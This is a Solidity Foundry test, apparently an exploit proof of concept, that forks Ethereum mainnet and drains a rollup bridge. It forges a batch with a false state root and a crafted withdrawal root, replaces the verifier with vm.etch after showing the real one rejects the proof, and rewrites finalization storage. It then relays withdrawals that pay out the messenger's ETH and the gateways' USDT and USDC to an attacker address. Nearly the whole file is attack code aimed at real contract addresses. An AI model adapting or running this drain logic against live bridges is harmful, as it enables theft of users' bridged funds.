// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function warp(uint256) external; function prank(address) external; function etch(address, bytes calldata) external; function expectRevert() external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external returns (bytes32); function deal(address, uint256) external; function record() external; function accesses(address) external returns (bytes32[] memory, bytes32[] memory); }
struct BD { uint8 version; bytes parentBatchHeader; uint64 lastBlockNumber; uint16 numL1Messages; bytes32 prevStateRoot; bytes32 postStateRoot; bytes32 withdrawalRoot; }
interface IR { function commitBatchWithProof(BD calldata, bytes calldata, bytes calldata) external; function commitBatch(BD calldata) external payable; function finalizeBatch(bytes calldata) external; function lastCommittedBatchIndex() external view returns (uint256); function lastFinalizedBatchIndex() external view returns (uint256); function committedBatches(uint256) external view returns (bytes32); function committedStateRoots(uint256) external view returns (bytes32); function finalizedStateRoots(uint256) external view returns (bytes32); function withdrawalRoots(bytes32) external view returns (bool); }
interface IM { function proveAndRelayMessage(address, address, uint256, uint256, bytes memory, bytes32[32] calldata, bytes32) external; function currentETHRateLimiterState() external view returns (uint128, uint32, bool, uint128, uint128); }
interface IG { function getL2ERC20Address(address) external view returns (address); function counterpart() external view returns (address); }
interface IE { function balanceOf(address) external view returns (uint256); }
interface IL2U { function l2USDC() external view returns (address); }
contract MT {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IR constant R = IR(0x759894Ced0e6af42c26668076Ffa84d02E3CeF60); IM constant M = IM(0xDc71366EFFA760804DCFC3EDF87fa2A6f1623304);
    address constant V = 0x9774CE99E8Ab3f13582bC6c2Bd2832e5A25C4624; address constant ME = address(0xBEEF); address constant GW = 0x44c28f61A5C2Dd24Fc71D7Df8E85e18af4ab2Bd8; address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    bytes hdr = hex"02000000000001193100000000000000000000000000006cc73a2c3ebc713ddfe996b963175fddddc1a288ef73f308ba9d3f44cec353a03fc0cd37bfc514d46bf69907b20cc60a9a3be08f53da93fe7ac95c446223485d41540629a514ba12fbfba5fb8ee3e1882325999631f038caf4faeb1d989f3f71d55d63d99bf37de4616a277f201e064aa6f056746e84bc6b84125847ce8c7d4356564d935544a42d697ce98e31f47c6af3da454f1b19b040635b88d544be9ce16ca800000000000000000000000000000000000000000000000000000000000000000335f03a98c93eb269d6bb121b4631c8c8f01e614d15e3ea4bb034e2719e37740000000001e6c213";
    event log_named_uint(string k, uint256 v); event log_named_string(string k, string v); event log_named_bytes(string k, bytes v);
    address constant GC = 0x2C8314f5AADa5D7a9D32eeFebFc43aCCAbe1b289; address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48; bytes m2;
    bytes32[32] pf; bytes32 root; bytes hb; uint256 ethAmt; bytes m1;
    function h(address f, address t, uint256 v, uint256 n, bytes memory m) internal pure returns (bytes32) { return keccak256(abi.encodeWithSignature("relayMessage(address,address,uint256,uint256,bytes)", f, t, v, n, m)); }
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26700000); }
    // slot whose value equals v, among the slots that call reads
    function slotOf(bytes memory call_, bytes32 v) internal returns (bytes32) { vm.record(); (bool ok,) = address(R).staticcall(call_); require(ok); (bytes32[] memory r,) = vm.accesses(address(R)); for (uint i; i < r.length; i++) if (vm.load(address(R), r[i]) == v) return r[i]; revert("slot"); }
    function build(bool bad) internal returns (BD memory b) {
        (, , bool on, uint128 cap, uint128 rate) = M.currentETHRateLimiterState(); emit log_named_uint("limiter on", on ? 1 : 0); emit log_named_uint("capacity", cap); emit log_named_uint("rate per day", uint256(rate) * 86400); emit log_named_uint("messenger ETH", address(M).balance);
        ethAmt = on ? cap : address(M).balance; if (ethAmt > address(M).balance) ethAmt = address(M).balance;
        m1 = abi.encodeWithSignature("finalizeWithdrawERC20(address,address,address,address,uint256,bytes)", USDT, IG(GW).getL2ERC20Address(USDT), ME, ME, IE(USDT).balanceOf(GW), "");
        bytes32 l0 = h(ME, ME, ethAmt, 0, ""); bytes32 l1 = h(IG(GW).counterpart(), GW, 0, 1, m1); { uint256 q = IE(USDC).balanceOf(GC); (, bytes memory z) = GC.staticcall(abi.encodeWithSignature("totalBridgedUSDC()")); uint256 w = abi.decode(z, (uint256)); emit log_named_uint("USDC held", q); emit log_named_uint("USDC counted as bridged", w); m2 = abi.encodeWithSignature("finalizeWithdrawERC20(address,address,address,address,uint256,bytes)", USDC, IL2U(GC).l2USDC(), ME, ME, q < w ? q : w, ""); }
        bytes32 l2 = h(IG(GC).counterpart(), GC, 0, 2, m2); bytes32 n = keccak256(abi.encodePacked(keccak256(abi.encodePacked(l0, l1)), keccak256(abi.encodePacked(l2, bytes32(0))))); for (uint i = 2; i < 32; i++) n = keccak256(abi.encodePacked(n, bytes32(0))); root = n;
        uint256 last = R.lastCommittedBatchIndex(); require(keccak256(hdr) == R.committedBatches(last), "parent header");
        b = BD(1, hdr, uint64(bytes8(0)) + 999999999, 0, R.committedStateRoots(last), keccak256("false state"), root); bad;
    }
    function header(BD memory b) internal view returns (bytes memory) {
        uint256 last = R.lastCommittedBatchIndex(); uint64 pp; bytes memory p = hdr; assembly { pp := shr(192, mload(add(p, 49))) }
        return abi.encodePacked(uint8(1), uint64(last + 1), uint64(0), pp, bytes32(DH), bytes32(0x010657f37554c781402a22917dee2f75def7ab966d7b770905398eba3c444014), b.prevStateRoot, b.postStateRoot, b.withdrawalRoot, bytes32(0), keccak256(hdr), b.lastBlockNumber);
    }
    bytes32 DH;
    function testStall() public {
        BD memory b = build(false); vm.warp(block.timestamp + 7 days + 1);
        DH = keccak256(abi.encodePacked(b.lastBlockNumber, uint16(0))); hb = header(b);
        vm.prank(ME); (bool ok, bytes memory e) = address(R).call(abi.encodeWithSelector(IR.commitBatchWithProof.selector, b, hb, bytes(hex"11"))); emit log_named_uint("real verifier accepts", ok ? 1 : 0); emit log_named_bytes("revert", e); require(!ok);
        vm.etch(V, hex"00"); vm.prank(ME); R.commitBatchWithProof(b, hb, hex"11");
        uint256 last = R.lastCommittedBatchIndex(); // the honest batches before it finalize on their own two days after they are posted; skip to there
        bytes32 s1 = slotOf(abi.encodeWithSelector(IR.lastFinalizedBatchIndex.selector), bytes32(R.lastFinalizedBatchIndex())); vm.store(address(R), s1, bytes32(last - 1));
        vm.record(); R.finalizedStateRoots(last - 1); (bytes32[] memory r,) = vm.accesses(address(R)); vm.store(address(R), r[r.length - 1], b.prevStateRoot);
        vm.prank(ME); R.finalizeBatch(hb); require(R.withdrawalRoots(root), "root"); pay();
    }
    function pay() internal {
        bytes32 l0 = h(ME, ME, ethAmt, 0, ""); bytes32 l1 = h(IG(GW).counterpart(), GW, 0, 1, m1);
        bytes32 l2 = h(IG(GC).counterpart(), GC, 0, 2, m2); pf[1] = keccak256(abi.encodePacked(l2, bytes32(0))); uint256 e0 = ME.balance; pf[0] = l1; vm.prank(ME); M.proveAndRelayMessage(ME, ME, ethAmt, 0, "", pf, root); emit log_named_uint("ETH paid", ME.balance - e0);
        address cp = IG(GW).counterpart(); pf[0] = l0; vm.prank(ME); M.proveAndRelayMessage(cp, GW, 0, 1, m1, pf, root); emit log_named_uint("USDT paid", IE(USDT).balanceOf(ME)); emit log_named_uint("USDT left", IE(USDT).balanceOf(GW));
        pf[0] = bytes32(0); pf[1] = keccak256(abi.encodePacked(l0, l1)); address cc = IG(GC).counterpart(); vm.prank(ME); M.proveAndRelayMessage(cc, GC, 0, 2, m2, pf, root); emit log_named_uint("USDC paid", IE(USDC).balanceOf(ME)); emit log_named_uint("USDC left", IE(USDC).balanceOf(GC));
    }
}
